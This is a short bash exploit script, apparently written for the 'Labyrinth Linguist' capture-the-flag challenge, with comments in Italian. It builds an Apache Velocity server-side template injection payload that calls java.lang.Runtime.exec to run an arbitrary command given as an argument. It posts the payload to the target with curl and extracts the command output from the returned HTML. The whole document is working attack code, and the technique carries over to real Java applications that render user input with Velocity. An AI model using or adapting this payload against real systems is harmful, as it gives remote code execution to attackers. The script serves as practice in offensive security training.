#!/bin/bash
# RCE via Apache Velocity SSTI (Labyrinth Linguist)
# Legge tutto l'output del comando in un colpo solo con java.util.Scanner (delimitatore \A)
# Uso: ./13_velocity_rce.sh "comando"   (default: id)
TARGET="${TARGET:-http://154.57.164.82:30146}"
CMD="${1:-id}"

q="'"
PAYLOAD="#set(\$x=${q}${q})"
PAYLOAD+="#set(\$rt=\$x.class.forName(${q}java.lang.Runtime${q}))"
PAYLOAD+="#set(\$ex=\$rt.getRuntime().exec(${q}${CMD}${q}))"
PAYLOAD+="\$ex.waitFor()"
PAYLOAD+="#set(\$is=\$ex.getInputStream())"
PAYLOAD+="#set(\$sc=\$x.class.forName(${q}java.util.Scanner${q}).getConstructor(\$x.class.forName(${q}java.io.InputStream${q})).newInstance(\$is))"
PAYLOAD+="#set(\$sc=\$sc.useDelimiter(${q}\\A${q}))"
PAYLOAD+="\$sc.next()"

echo "[*] Target : ${TARGET}"
echo "[*] Comando: ${CMD}"
echo "[*] Output:"
echo "==================================="
curl -sk "${TARGET}/" --data-urlencode "text=${PAYLOAD}" \
  | sed -n '/<h2 class="fire">/,/<\/h2>/p' \
  | sed 's#.*<h2 class="fire">##; s#</h2>.*##'
echo "==================================="
